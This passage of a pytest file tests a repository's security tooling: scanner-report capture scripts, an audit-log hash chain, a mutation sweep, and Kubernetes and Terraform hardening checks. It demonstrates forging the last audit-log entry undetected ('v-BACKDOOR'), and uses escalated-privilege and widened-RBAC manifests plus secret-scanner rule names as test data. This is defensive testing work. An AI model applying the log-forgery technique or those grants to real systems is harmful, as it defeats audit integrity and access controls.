    # A Trivy run that read no file is not a clean reading.
    unread = tmp_path / "unread.json"
    unread.write_text('{"CreatedAt": "2020-01-02T03:04:05Z", "Results": []}')
    assert run("trivy", str(unread)) == 2, "a trivy run that read nothing was accepted"
    # A Trivy run of another scanner: a vulnerability scan's Results count no
    # misconfiguration.
    vulns = tmp_path / "vulns.json"
    vulns.write_text('{"CreatedAt": "2020-01-02T03:04:05Z", '
                     '"Results": [{"Target": "requirements.txt", '
                     '"Class": "lang-pkgs"}]}')
    assert run("trivy", str(vulns)) == 2, "a trivy vulnerability scan was accepted"
    # Valid JSON of another shape is refused by a message, not a traceback.
    for tool, body in (("trivy", "[]"), ("trivy", "null"),
                       ("gitleaks", "null"), ("gitleaks", "[1]"),
                       ("gitleaks", "[{}]"), ("gitleaks", "{}"),
                       ("gitleaks", '{"hello": 1}'),
                       ("gitleaks", '{"CreatedAt": "2020-01-02T03:04:05Z", '
                                    '"Results": [{"Class": "config"}]}')):
        shaped = tmp_path / "shape.json"
        shaped.write_text(body)
        assert run(tool, str(shaped)) == 2, (tool, body)
    assert written() == [], (
        "a refused capture still wrote %r" % (written(),))

    # A valid one is accepted, or every refusal above is satisfied by a
    # main() that refuses everything.
    good = tmp_path / "good.json"
    good.write_text('{"CreatedAt": "2020-01-02T03:04:05Z", '
                    '"Results": [{"Target": "k8s/fleet.yaml", '
                    '"Class": "config"}]}')
    assert run("trivy", str(good)) == 0, "a valid zero-finding report is a valid reading"
    assert written() == ["trivy_reading.json"], written()
    import json as _json
    assert _json.loads((out / "trivy_reading.json").read_text())["total"] == 0

    # Gitleaks is exempt by a fact about the tool, not by an exception: its
    # report is a bare list and carries no stamp, so an empty one is valid.
    empty = tmp_path / "gl.json"
    empty.write_text("[]")
    assert run("gitleaks", str(empty)) == 0
    assert "gitleaks_reading.json" in written()


def test_the_published_gitleaks_reading_publishes_no_date_it_cannot_check():
    """The gitleaks reading is honest about what its tool does not record.

    Gitleaks stamps nothing. Its JSON report is a bare list of findings, and a
    clean tree makes it `[]`, with no timestamp, no version, no record that
    anything ran. Bandit's chain works because `generated_at` is the tool's
    own stamp and the capture copies it; there is no such field here, so a
    date in the gitleaks reading could only have been constructed by the
    capture script, which is the untethered sentence the whole chain exists to
    prevent.

    The absence is the assertion. This pins that the reading carries no date,
    that it says why, and that SECURITY.md claims none, which is a stronger
    guarantee than a date nobody can check, and the opposite of what a
    confident document would write.
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    reading = json.loads(
        (root / "security" / "gitleaks_reading.json").read_text())
    cap = _capture_scan()
    scan = (root / "scripts" / "security_scan.sh").read_text()

    assert reading["image"] == cap.image_digest(scan, "GITLEAKS"), (
        "the reading was taken from %r and the scanner runs %r"
        % (reading["image"], cap.image_digest(scan, "GITLEAKS")))
    assert reading["generated_at"] is None, (
        "the gitleaks reading carries a date (%r) and gitleaks stamps none, "
        "so it was constructed rather than copied"
        % (reading["generated_at"],))
    assert reading.get("generated_at_absent_because"), (
        "the reading omits a date and does not say why, which reads as an "
        "oversight rather than as the deliberate refusal it is")

    # The capture script refuses to invent one. A no-op assertion on the file
    # above would pass against a script that had started constructing dates
    # and simply had not been re-run, so the behavior is exercised directly.
    built = cap.gitleaks_reading([], "img@sha256:abc")
    assert built["generated_at"] is None, (
        "capture_scan.py now constructs a gitleaks date: %r"
        % (built["generated_at"],))
    assert built["total"] == 0 and built["by_rule"] == {}

    # It counts real findings when there are any, so "0" is a measurement and
    # not the only number this code can produce. The empty report and a scanner
    # that never ran look identical, and SECURITY.md says so.
    some = cap.gitleaks_reading(
        [{"RuleID": "aws-access-token"}, {"RuleID": "aws-access-token"},
         {"RuleID": "generic-api-key"}], "img@sha256:abc")
    assert some["total"] == 3
    assert some["by_rule"] == {"aws-access-token": 2, "generic-api-key": 1}

    assert reading["total"] == 0, (
        "the gitleaks reading holds %d finding(s); SECURITY.md says there are "
        "no leaks and README.md repeats it" % reading["total"])
    security = re.sub(r"\s+", " ", (root / "SECURITY.md").read_text())
    assert "Gitleaks reports no leaks" in security, (
        "SECURITY.md no longer states the gitleaks result")
    assert "NO DATE IS CLAIMED FOR GITLEAKS" in security, (
        "SECURITY.md no longer says it claims no gitleaks date, so nothing "
        "stops one being added that nothing could check")
    # The sentence is a claim and this checks the claim is True. Asserting
    # only that the words are present pins that the promise was made, not that
    # it was kept: a date added to the gitleaks paragraph satisfies the
    # substring and falsifies the document in the same edit. Scoped to text
    # that is about gitleaks, and not to a window of characters: a +/-400
    # character window would fail on trivy's own legitimate "STAMPED ... BY
    # TRIVY" one sentence earlier. A check that cannot tell whose date it
    # found would have to be switched off the first time it fired, which is
    # how checks die.
    result = re.search(r"Gitleaks reports no leaks[^.]*\.", security)
    assert result, "the gitleaks result sentence is gone"
    explain = re.search(r"GITLEAKS STAMPS NOTHING.*?(?=[A-Z]{4,} |$)", security)
    assert explain, "SECURITY.md no longer explains that gitleaks stamps nothing"
    for label, text in (("the result sentence", result.group(0)),
                        ("the gitleaks paragraph", explain.group(0))):
        stray = re.findall(r"\d{4}-\d{2}-\d{2}", text)
        assert not stray, (
            "a date appears in %s (%s). gitleaks stamps nothing, so a date "
            "there was constructed here and nothing can check it against the "
            "run." % (label, ", ".join(stray)))


# --- behaviors that could be deleted with the suite green ---------------
#
# Several tests below pin behavior that already exists and that could be
# deleted with the whole suite green: a call site nothing exercised, an
# order nothing observed, a guard probed only where it could not matter.

def test_the_newest_audit_entry_can_be_edited_and_only_an_anchor_catches_it():
    """The one entry a self-contained chain cannot protect.

    `registry/audit.py` does not claim an entry "cannot be removed or edited
    without breaking every hash after it". The last entry has no hash after
    it: edit its payload, recompute only its own `this`, and `verify()`
    returns (True, None). That is one field and one hash, far cheaper than
    the entry-by-entry rebuild README.md documents, and it becomes PERMANENT
    the moment anyone appends honestly afterwards, because `append` chains
    from whatever `this` it finds.

    Both halves are asserted. The bound, so the docstring cannot claim more;
    and the anchor, so the bound is not the end of the story.
    """
    log = AuditLog()
    log.append(0, "trainer", "register", {"version": "v1"})
    log.append(1, "release-manager", "approve", {"version": "v1"})
    log.append(2, "release-pipeline", "promote", {"version": "v1"})
    published_head = log.entries[-1]["this"]

    tail = log.entries[-1]
    tail["payload"] = {"version": "v-BACKDOOR"}
    tail["this"] = audit_hash(tail)

    # THE BOUND, stated as a test so the docstring cannot drift back.
    assert log.verify() == (True, None), (
        "an unanchored verify() now catches a tail edit; if that is a real "
        "improvement, this test and registry/audit.py's docstring both need "
        "to say so")
    # The anchor is the only check that can catch it.
    ok, bad = log.verify(expected_head=published_head)
    assert not ok and bad == 2, (
        "a head hash published before the edit did not catch it: %r"
        % ((ok, bad),))

    # It is permanent once anything honest lands on top.
    log.append(3, "incident-responder", "rollback", {"version": "v1"})
    assert log.verify() == (True, None)
    assert log.entries[2]["payload"] == {"version": "v-BACKDOOR"}, (
        "the forged entry did not survive, so this test no longer describes "
        "the attack it names")




def _narrowed_run(cfg):
    """Whether this run collects less than the whole suite: `-k`, `-m`,
    `--deselect`, `--ignore`, `--ignore-glob`, `--lf`, `--sw`, a node id, or
    a path that is neither tests/ nor a directory holding it."""
    tests_dir = pathlib.Path(__file__).resolve().parent
    paths = [(pathlib.Path(cfg.invocation_params.dir) / a).resolve()
             for a in cfg.args]
    return bool(getattr(cfg.option, "keyword", "")
                or getattr(cfg.option, "markexpr", "")
                or getattr(cfg.option, "deselect", None)
                or getattr(cfg.option, "ignore", None)
                or getattr(cfg.option, "ignore_glob", None)
                or getattr(cfg.option, "lf", False)
                or getattr(cfg.option, "stepwise", False)
                or any(path != tests_dir and path not in tests_dir.parents
                       for path in paths))


def test_a_run_of_one_file_is_narrowed_and_a_run_of_the_suite_is_not():
    """tests/, the repository root and no argument at all run the whole
    suite; one file, a node id, -k, -m, --deselect, --ignore, --ignore-glob,
    --lf and --sw do not."""
    import types
    tests_dir = pathlib.Path(__file__).resolve().parent
    root = tests_dir.parent

    def cfg(*args, **option):
        values = dict(keyword="", markexpr="", deselect=None, ignore=None,
                      ignore_glob=None, lf=False, stepwise=False)
        values.update(option)
        return types.SimpleNamespace(
            args=list(args), invocation_params=types.SimpleNamespace(dir=root),
            option=types.SimpleNamespace(**values))
    for whole in (cfg(), cfg("tests"), cfg("tests/"), cfg("."),
                  cfg(str(root)), cfg(str(tests_dir))):
        assert _narrowed_run(whole) is False, whole.args
    for part in (cfg("tests/test_experiments.py"),
                 cfg("tests/test_registry.py::test_x"),
                 cfg("tests", keyword="sweep"),
                 cfg("tests", markexpr="live"),
                 cfg("tests", deselect=["tests/test_x.py::t"]),
                 cfg("tests", ignore=["tests/test_registry.py"]),
                 cfg("tests", ignore_glob=["*registry*"]),
                 cfg("tests", lf=True), cfg("tests", stepwise=True)):
        assert _narrowed_run(part) is True, (part.args, vars(part.option))


def test_the_sample_run_pytest_count_is_the_count_this_suite_collects(request):
    """SAMPLE_RUN.md's test count is the count this suite collects.

    The capture's opening paragraph says "Nothing here is retyped and no
    number here was entered by hand", so the `N passed` line has to equal the
    number of tests collected. Counting `def test_` lines compares two
    different quantities, because pytest counts each parameterized case
    separately, and running pytest in a subprocess inside the suite would
    move this repository's own published bandit figures. The session itself
    knows the number. pytest hands every test its own session, and
    `session.testscollected` is exactly the figure the capture prints, with
    no subprocess, no new import, no counting of decorators.

    A narrowed run is skipped rather than failed. `-k`, `-m`, a node id or a
    path inside tests/, one file, say, collects fewer tests, and failing
    then would punish the normal way of running one test while you work on
    it. A path is whole when it is tests/ or a directory that holds it.
    """
    if _narrowed_run(request.config):
        pytest.skip("a narrowed run collects fewer tests; run the whole suite")
    root = pathlib.Path(__file__).resolve().parent.parent
    capture = (root / "SAMPLE_RUN.md").read_text()
    m = re.search(r"^(\d+) passed in ", capture, re.M)
    assert m, "SAMPLE_RUN.md no longer shows a pytest result line"
    assert int(m.group(1)) == request.session.testscollected, (
        "SAMPLE_RUN.md publishes %s passed and this suite collects %d -- the "
        "capture is of a different tree, and the file says nothing in it was "
        "entered by hand" % (m.group(1), request.session.testscollected))


def test_the_sweep_installs_its_recovery_before_the_mutant_reaches_disk(
        tmp_path, monkeypatch):
    """The order, watched as it happens; the sibling below can only see the
    end state.

    `test_the_sweep_installs_its_recovery_before_it_patches_anything` asserts
    from inside the patch window, which is after BOTH the record and the write
    have run, so it sees presence and never sequence. Moving the whole
    handler-install block to AFTER `p.write_text` leaves it green, and a
    SIGTERM in that gap leaves the mutant on disk with no handler to undo it.
    This one records whether the file was already mutated at the moment each
    recovery step ran. A constant cannot fake that and neither can a reorder:
    if the write happens first, every step reports a mutated file.
    """
    mod = _sweep_module()
    entry = dict(mod.MUTATIONS[0])
    original = (pathlib.Path(__file__).resolve().parent.parent
                / entry["file"]).read_text()
    target = tmp_path / entry["file"]
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text(original)
    monkeypatch.setattr(mod, "ROOT", tmp_path)
    monkeypatch.setattr(mod, "SENTINEL", tmp_path / ".mutation-sweep-mutating")
    monkeypatch.setattr(mod, "purge_bytecode", lambda: None)

    order = []

    real_record = mod._record_mutation

    def recording(m, o):
        order.append(("record", target.read_text() != original))
        return real_record(m, o)

    real_signal = mod.signal.signal

    def installing(sig, handler):
        order.append(("handler", target.read_text() != original))
        return real_signal(sig, handler)

    monkeypatch.setattr(mod, "_record_mutation", recording)
    monkeypatch.setattr(mod.signal, "signal", installing)

    class _Runner:
        def run(self, *a, **k):
            class _R:
                returncode, stdout, stderr = 1, "1 failed", ""
            return _R()

    monkeypatch.setattr(mod, "subprocess", _Runner())
    mod.run_one(entry)

    assert order, "neither the sentinel nor the handler was installed at all"
    # The steps that happen before the mutant reaches disk are the claim.
    # `run_one` ALSO calls signal.signal in its `finally`, to put the previous
    # handlers back, and that happens while the file is still mutated because
    # `restore_target` runs after it. Asserting "no recovery step ever saw a
    # mutated file" would therefore fail on correct code. What has to be true
    # is that a record AND a handler are installed while the file is still
    # clean.
    first_mutated = next((i for i, (_s, m) in enumerate(order) if m),
                         len(order))
    before = [step for step, _ in order[:first_mutated]]
    assert "record" in before, (
        "the mutant reached disk before run_one recorded it; the steps that "
        "ran on a clean file were %r" % (before,))
    assert "handler" in before, (
        "the mutant reached disk before any restoring signal handler was "
        "installed, so a SIGTERM in that gap leaves it there with nothing to "
        "put it back; the steps that ran on a clean file were %r" % (before,))


def test_the_sweep_installs_its_recovery_before_it_patches_anything(tmp_path,
                                                                    monkeypatch):
    """The three call sites in `run_one` are exercised.

    The recovery mechanism's pieces are tested directly; this asserts that
    `run_one` records and that it installs the handler, so deleting any of
    the three call sites cannot leave the suite green, which would be a
    gate disabled while still printing its reassuring sentence.

    The assertions are made from inside the patch window, by a fake runner
    standing where pytest would be: that is the only moment at which the
    sentinel and the handler are observable.
    """
    mod = _sweep_module()
    entry = dict(mod.MUTATIONS[0])
    original = (pathlib.Path(__file__).resolve().parent.parent
                / entry["file"]).read_text()
    target = tmp_path / entry["file"]
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text(original)
    monkeypatch.setattr(mod, "ROOT", tmp_path)
    monkeypatch.setattr(mod, "SENTINEL", tmp_path / ".mutation-sweep-mutating")
    monkeypatch.setattr(mod, "purge_bytecode", lambda: None)

    seen = {}

    class _Runner:
        def run(self, *a, **k):
            seen["mutated"] = target.read_text() != original
            seen["sentinel"] = mod.SENTINEL.exists()
            seen["names_the_file"] = (
                mod.SENTINEL.exists()
                and entry["file"] in mod.SENTINEL.read_text())
            seen["handler"] = signal.getsignal(signal.SIGTERM)

            class _R:
                returncode, stdout, stderr = 1, "1 failed", ""
            return _R()

    monkeypatch.setattr(mod, "subprocess", _Runner())
    mod.run_one(entry)

    assert seen["mutated"], "run_one never applied the patch"
    assert seen["sentinel"], (
        "run_one patched a tracked module without recording a sentinel, so a "
        "kill would leave the mutant with nothing naming it")
    assert seen["names_the_file"], "the sentinel does not name the patched file"
    assert callable(seen["handler"]) and seen["handler"] not in (
        signal.SIG_DFL, signal.SIG_IGN), (
        "run_one did not install a restoring SIGTERM handler, so a signal "
        "would leave the mutant on disk: %r" % (seen["handler"],))
    # It put everything back.
    assert target.read_text() == original
    assert not mod.SENTINEL.exists()
    assert signal.getsignal(signal.SIGTERM) is not seen["handler"], (
        "the previous SIGTERM disposition was not restored")


def test_the_dirty_tree_argv_is_one_git_actually_accepts():
    """The argv, SENT TO GIT, because that is what proves it is accepted.

    Asserting only that `-c` appears at a lower index than `status` would be
    satisfied by `["git", "-c", "-C", ROOT, "status", "--porcelain"]`, which
    git rejects outright with exit 128: a check on the SHAPE of a command
    line rather than on whether the command runs.

    `mod.subprocess` is used here instead of an import of subprocess: this
    suite's own published bandit figures count `import subprocess` per file,
    and a gate that moves the thing it measures is the wrong gate. It is
    skipped in a tree with no `.git`, where there is no git to ask.
    """
    mod = _sweep_module()
    if not (mod.ROOT / ".git").exists():
        pytest.skip("this tree has no .git, so git cannot be asked")

    class _Recorder:
        def __init__(self):
            self.argv = None

        def run(self, *a, **k):
            self.argv = a[0]

            class _R:
                returncode, stdout, stderr = 0, "", ""
            return _R()

    real = mod.subprocess
    try:
        rec = _Recorder()
        mod.subprocess = rec
        mod.tree_is_clean()
        argv = list(rec.argv)
    finally:
        mod.subprocess = real

    assert argv[0] == "git" and "status" in argv, argv
    proof = real.run(argv, capture_output=True, text=True)
    assert proof.returncode not in (128, 129), (
        "git REFUSES the command line this function builds (exit %d: %s). A "
        "refused invocation reads nothing, and the branch below turns that "
        "into 'clean'." % (proof.returncode, proof.stderr.strip()[:120]))


def test_the_sweep_clears_the_sentinel_only_after_the_file_is_back():
    """The order, observed and not inferred.

    The fakes record the order in which the file comes back and the sentinel
    is cleared, so swapping the two lines turns it red. The order is the
    whole reason the sentinel is evidence: clear it first and there is an
    instant in which a mutant is on disk with nothing naming it.
    """
    mod = _sweep_module()
    order = []

    class _Target:
        def write_text(self, text):
            order.append("restore")

    class _Sentinel:
        def unlink(self, missing_ok=False):
            order.append("clear sentinel")

    real = mod.SENTINEL
    try:
        mod.SENTINEL = _Sentinel()
        mod.restore_target(_Target(), "ORIGINAL\n")
    finally:
        mod.SENTINEL = real
    assert order == ["restore", "clear sentinel"], (
        "the sentinel was cleared before the file came back: %r" % (order,))


def test_the_heredoc_guard_refuses_a_bool_at_the_start_of_the_text():
    """`type(end) is int` AND NOT `isinstance`, probed where it can matter.

    The guard's docstring gives a reason, bool subclasses int, so
    `isinstance(True, int)` is True, and a probe at i == 4 cannot show it,
    where `True > 4` is False and `isinstance` would refuse `True` anyway. AT
    i == 0, `True > 0` IS TRUE, so the two spellings differ and the
    docstring's reason is the only thing keeping the loop bounded.
    """
    mod = _infra_module()
    real = mod._skip_heredoc
    try:
        mod._skip_heredoc = lambda t, i: True
        assert mod._heredoc_jump("<<EOT\nbody\nEOT\n", 0) is None, (
            "`True` was accepted as an index to continue from 0, which is the "
            "case `isinstance` cannot refuse and `type(...) is int` can")
    finally:
        mod._skip_heredoc = real


def test_the_bandit_capture_refuses_a_moving_tag_and_a_failed_run():
    """The two most likely inputs, and a 'digest' that is a tag.

    `BANDIT="bandit:latest"` parses perfectly and would be published as the
    reading's image while SECURITY.md calls it a pinned digest. The missing
    and truncated JSON cases are what a failed `docker run >` leaves behind,
    so they are the two most likely inputs this script ever sees and each one
    has to produce a message rather than a traceback.
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    import importlib.util
    spec = importlib.util.spec_from_file_location(
        "capture_bandit_paths", root / "scripts" / "capture_bandit.py")
    cap = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(cap)

    assert cap.image_digest('BANDIT="bandit:latest"') is None
    assert cap.image_digest('BANDIT="$SOME_TAG"') is None
    assert cap.image_digest('BANDIT="x@sha256:' + "a" * 64 + '"') is not None
    # The real script still parses, or the refusals above prove nothing.
    assert cap.image_digest((root / "scripts" / "security_scan.sh").read_text()), (
        "security_scan.sh's BANDIT= line no longer names an @sha256: digest")


def test_the_bandit_capture_refuses_a_missing_or_truncated_run(
        tmp_path, monkeypatch, capsys):
    """The other half of the sentence above.

    The test above says the missing and truncated cases "each one has to
    produce a message rather than a traceback". This one calls `main()` on
    both inputs and requires a message AND the exit code, and it requires
    that nothing was written: a refusal that still writes the reading has not
    refused.
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    import importlib.util
    spec = importlib.util.spec_from_file_location(
        "capture_bandit_main", root / "scripts" / "capture_bandit.py")
    cap = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(cap)
    # The reading is redirected so a refusal test cannot touch the shipped
    # file even if the refusal it is testing has been removed.
    out = tmp_path / "reading.json"
    monkeypatch.setattr(cap, "READING", out)

    missing = tmp_path / "never-written.json"
    monkeypatch.setattr(cap.sys, "argv", ["capture_bandit.py", str(missing)])
    assert cap.main() == 2
    said = capsys.readouterr().out
    assert str(missing) in said and "docker run" in said
    assert "Traceback" not in said

    truncated = tmp_path / "half.json"
    truncated.write_text('{"results": [{"test_id": "B10')
    monkeypatch.setattr(cap.sys, "argv", ["capture_bandit.py", str(truncated)])
    assert cap.main() == 2
    said = capsys.readouterr().out
    assert "not valid JSON" in said and "Traceback" not in said

    for body in ("[]", "null"):
        shaped = tmp_path / "shape.json"
        shaped.write_text(body)
        monkeypatch.setattr(cap.sys, "argv", ["capture_bandit.py", str(shaped)])
        assert cap.main() == 2, body
        assert "another shape" in capsys.readouterr().out

    # A run that could not read its files, or read no lines, is refused.
    for body in ('{"errors": [{"filename": "/src/a.py"}], "results": [], '
                 '"generated_at": "2020-01-02T03:04:05Z", '
                 '"metrics": {"_totals": {"loc": 10}}}',
                 '{"errors": [], "results": [], '
                 '"generated_at": "2020-01-02T03:04:05Z", '
                 '"metrics": {"_totals": {"loc": 0}}}'):
        shaped = tmp_path / "unread.json"
        shaped.write_text(body)
        monkeypatch.setattr(cap.sys, "argv", ["capture_bandit.py", str(shaped)])
        assert cap.main() == 2, body
        assert "errors or no lines scanned" in capsys.readouterr().out

    assert not out.exists(), "a refused capture wrote a reading anyway"


# --- the HCL scanners' bound, and the sweep's git and recovery checks ----

def _infra_module():
    import importlib.util
    spec = importlib.util.spec_from_file_location(
        "check_infra_jump", pathlib.Path(__file__).resolve().parent.parent
        / "scripts" / "check_infra_claims.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def _sweep_module():
    import importlib.util
    spec = importlib.util.spec_from_file_location(
        "mutation_suite_repair", pathlib.Path(__file__).resolve().parent.parent
        / "scripts" / "mutation_suite.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def _run_one_claim(mod, name, rel, edit, capsys):
    """main() over one invariant with `rel` edited; (exit code, output)."""
    claim = next(i for i in mod.INVARIANTS if i[0] == name)
    original = mod._text(rel)
    mod.INVARIANTS[:] = [claim]
    mod._OVERRIDES[rel] = edit(original)
    capsys.readouterr()
    try:
        mod.main()
        code = 0
    except SystemExit as exc:
        code = exc.code
    finally:
        mod._OVERRIDES.clear()
    return code, capsys.readouterr().out


def test_the_claims_check_fails_a_claim_that_is_neither_stated_nor_held(capsys):
    """A claim whose promise and enforcement have both gone fails the run,
    and a promise re-cased is still a promise."""
    mod = _infra_module()
    rel = "terraform/modules/cluster/main.tf"
    promise = ("# THE NODES ANSWER INSTANCE METADATA ONLY WITH A SESSION TOKEN, "
               "AND ONLY ONE\n# HOP AWAY.")
    no_template = ('\nresource "aws_eks_node_group" "extra2" {\n'
                   "  cluster_name  = aws_eks_cluster.this.name\n"
                   "  node_role_arn = aws_iam_role.node.arn\n"
                   "  subnet_ids    = var.subnet_ids\n}\n")
    assert mod._text(rel).count(promise) == 1

    code, out = _run_one_claim(
        mod, "the nodes require IMDSv2 one hop away", rel,
        lambda t: t.replace(promise, "# The nodes.") + no_template, capsys)
    assert code == 1, out
    assert "no longer promises this and the tree no longer does it" in out
    assert "each one is stated in the prose and holds in the tree" not in out

    mod = _infra_module()
    code, out = _run_one_claim(
        mod, "the nodes require IMDSv2 one hop away", rel,
        lambda t: t.replace(promise, promise.lower()) + no_template, capsys)
    assert code == 1, out
    assert "still promises this and the tree no longer does it" in out


def test_a_falsifier_that_only_crashes_its_predicate_proves_nothing():
    """A predicate that raises KeyError or a missed str.index on a broken tree
    has not decided anything, so the harness reports that falsifier; a
    reader's own ValueError refusal still counts as failing."""
    mod = _infra_module()
    rel = "terraform/main.tf"
    before = mod._text(rel).splitlines()[0]

    def lookup(_):
        def holds():
            if mod._text(rel).startswith("#X"):
                raise _
            return True
        return holds

    for exc, reported in ((KeyError("k"), True),
                          (ValueError("substring not found"), True),
                          (ValueError("a value this reader does not decode"), False)):
        mod.INVARIANTS[:] = [("probe", rel, "", lookup(exc),
                              [(rel, before, "#X" + before)])]
        found = mod.falsify()
        assert bool(found) is reported, (exc, found)
        if reported:
            assert "only by raising" in found[0], found


def test_a_hardened_container_is_accepted_whichever_key_it_lists_first():
    """YAML maps are unordered, so a container written `- image:` first is
    the same container as one written `- name:` first, and the hardening
    predicate reads both. The control is the same container with its
    securityContext removed, which must still be refused."""
    mod = _infra_module()
    rel = "k8s/fleet.yaml"
    original = mod._text(rel)
    name_first = ("        - name: robot\n"
                  "          image: IMAGE_URI@sha256:IMAGE_DIGEST\n")
    image_first = ("        - image: IMAGE_URI@sha256:IMAGE_DIGEST\n"
                   "          name: robot\n")
    assert original.count(name_first) == 1
    try:
        mod._OVERRIDES[rel] = original.replace(name_first, image_first)
        assert mod.every_workload_container_is_hardened() is True, (
            "a hardened container written image-first was refused")
        lines = original.replace(name_first, image_first).splitlines(True)
        at = lines.index("          securityContext:\n")
        end = at + 1
        while end < len(lines) and lines[end].startswith("            "):
            end += 1
        mod._OVERRIDES[rel] = "".join(lines[:at] + lines[end:])
        assert mod.every_workload_container_is_hardened() is False, (
            "an image-first container with no securityContext was accepted")
    finally:
        mod._OVERRIDES.clear()


def test_data_labels_and_image_volumes_are_not_read_as_workload_fields():
    """A ConfigMap's data, a label and an image volume are not containers or
    escalation fields, and both checkers accept them. The control is the same
    `add` under a container's `capabilities`, which must still be refused."""
    mod = _infra_module()
    k8s = _load_script("check_k8s_commands")
    rel = "k8s/data.yaml"
    data = ("apiVersion: v1\nkind: ConfigMap\nmetadata:\n"
            "  name: settings\n  namespace: fleetrb\n"
            "  labels:\n    privileged: \"true\"\n    image: label\n"
            "data:\n  add: NET_ADMIN\n  privileged: \"true\"\n"
            "  image: not-a-container\n  seccompProfile: Unconfined\n"
            "  podSpecPatch: text\n  serviceAccountName: deployer\n"
            "  args: \"--port=5000\"\n")
    stored = ("apiVersion: v1\nkind: Secret\nmetadata:\n"
              "  name: s\n  namespace: fleetrb\n"
              "  annotations: {privileged: \"true\", image: a}\n"
              "stringData: {privileged: \"true\", image: x, "
              "args: \"--port=2\"}\n"
              "binaryData: {hostNetwork: dHJ1ZQ==, args: \"--port=3\"}\n")
    listed = ("apiVersion: v1\nkind: List\nitems:\n"
              "  - apiVersion: v1\n    kind: ConfigMap\n"
              "    metadata: {name: listed, namespace: fleetrb}\n"
              "    data: {privileged: \"true\", image: x, "
              "args: \"--port=1\"}\n")
    volume = ("apiVersion: v1\nkind: Pod\nmetadata:\n  name: p\n"
              "spec:\n  securityContext:\n    seccompProfile:\n"
              "      type: RuntimeDefault\n"
              "  volumes:\n    - name: weights\n      image:\n"
              "        reference: r@sha256:aa\n")
    try:
        mod._CREATED[rel] = (data + "---\n" + volume + "---\n" + listed
                             + "---\n" + stored)
        assert mod.every_workload_container_is_hardened() is True, (
            "a ConfigMap's data, a label or an image volume was read as a "
            "workload field")
        assert mod.only_the_promote_step_runs_as_release() is True, (
            "a ConfigMap's data key serviceAccountName was read as an account")
        mod._CREATED[rel] = data.replace(
            "\ndata:\n", "\nspec:\n  containers:\n    - name: c\n"
            "      image: r@sha256:aa\n      securityContext:\n"
            "        allowPrivilegeEscalation: false\n"
            "        readOnlyRootFilesystem: true\n"
            "        runAsNonRoot: true\n"
            "        seccompProfile: {type: RuntimeDefault}\n"
            "        capabilities:\n          add: [NET_ADMIN]\n"
            "data:\n", 1)
        assert mod.every_workload_container_is_hardened() is False, (
            "a capability added under a container's capabilities was accepted")
    finally:
        mod._CREATED.clear()
    assert k8s._containers(data) == [], (
        "the command check read a ConfigMap's data as a container")
    assert k8s._containers(listed) == [], (
        "the command check read a listed ConfigMap's data as a container")
    assert k8s._containers(stored) == [], (
        "the command check read a Secret's data or annotations as a container")


def test_a_mapping_key_that_is_not_a_scalar_is_refused_by_both_checkers():
    """A sequence used as a key is a manifest neither checker can read, and
    each says so with the ValueError its main() reports, not a TypeError
    past it."""
    text = "apiVersion: v1\nkind: ConfigMap\ndata:\n  ? [a, b]\n  : c\n"
    mod = _infra_module()
    try:
        mod._CREATED["k8s/odd.yaml"] = text
        with pytest.raises(ValueError, match="not a scalar"):
            mod._manifest("k8s/odd.yaml")
    finally:
        mod._CREATED.clear()
    with pytest.raises(ValueError, match="not a scalar"):
        _load_script("check_k8s_commands")._containers(text)


def test_the_resume_check_reads_a_repinned_rbac_file(monkeypatch):
    """The digest pin refuses any edit to k8s/rbac.yaml; once a maintainer
    re-pins an edited file, the reading of its grants is what still holds
    the claim. Each edit below is re-pinned, and each is still refused; the
    control, the shipped file re-pinned, is accepted."""
    import hashlib
    mod = _infra_module()
    rel = "k8s/rbac.yaml"
    original = mod._text(rel)
    edits = [
        ("  kind: Role\n  name: workflow-approver\n",
         "  kind: ClusterRole\n  name: workflow-approver\n"),
        ("    name: fleetrb-approvers\n", "    name: everyone\n"),
        ('    resources: ["workflowtaskresults"]\n    verbs: ["create", "patch"]',
         '    resources: ["workflowtaskresults", "workflows"]\n'
         '    verbs: ["create"]'),
    ]
    try:
        for before, after in [("", "")] + edits:
            assert original.count(before) >= 1, before
            text = original.replace(before, after, 1) if before else original
            mod._OVERRIDES[rel] = text
            monkeypatch.setattr(mod, "EXPECTED_RBAC_SHA256",
                                hashlib.sha256(text.encode()).hexdigest())
            assert mod.only_the_approver_group_may_resume() is (not before), (
                before or "the shipped file, re-pinned")
    finally:
        mod._OVERRIDES.clear()


def test_the_permitted_volume_sources_are_exactly_the_four_named():
    """The hardening claim rests on this set: none of its members reaches the
    node, a disk or a credential, and a source added to it is a decision this
    test makes visible."""
    mod = _infra_module()
    assert mod._PERMITTED_VOLUMES == {"emptyDir", "configMap",
                                      "downwardAPI", "image"}


def test_an_unrelated_argo_object_is_reported_as_unreadable():
    """An Argo object beside the Workflow is a set the Workflow predicates do
    not read, so each says it cannot check the tree rather than report a
    property of the Workflow false."""
    mod = _infra_module()
    try:
        mod._CREATED["k8s/events.yaml"] = (
            "apiVersion: argoproj.io/v1alpha1\nkind: EventSource\n"
            "metadata: {name: e, namespace: fleetrb}\n")
        for predicate in (
                mod.the_promote_step_runs_as_release_and_approval_suspends,
                mod.only_the_promote_step_runs_as_release,
                mod.the_workflow_names_an_executor_account):
            with pytest.raises(ValueError, match="argoproj.io objects"):
                predicate()
    finally:
        mod._CREATED.clear()


def test_an_edit_to_the_pinned_rbac_file_is_reported_as_unpinned():
    """A changed k8s/rbac.yaml is a file the pin does not describe, and the
    check says that, not that the approver claim is false."""
    mod = _infra_module()
    rel = "k8s/rbac.yaml"
    try:
        mod._OVERRIDES[rel] = mod._text(rel) + "\n# a note\n"
        with pytest.raises(ValueError, match="EXPECTED_RBAC_SHA256"):
            mod.only_the_approver_group_may_resume()
    finally:
        mod._OVERRIDES.clear()


def test_an_edit_to_the_pinned_networkpolicy_file_is_reported_as_unpinned():
    """A changed k8s/networkpolicy.yaml is a file the pin does not describe,
    and the check says that, not that the MLflow claim is false."""
    mod = _infra_module()
    rel = "k8s/networkpolicy.yaml"
    try:
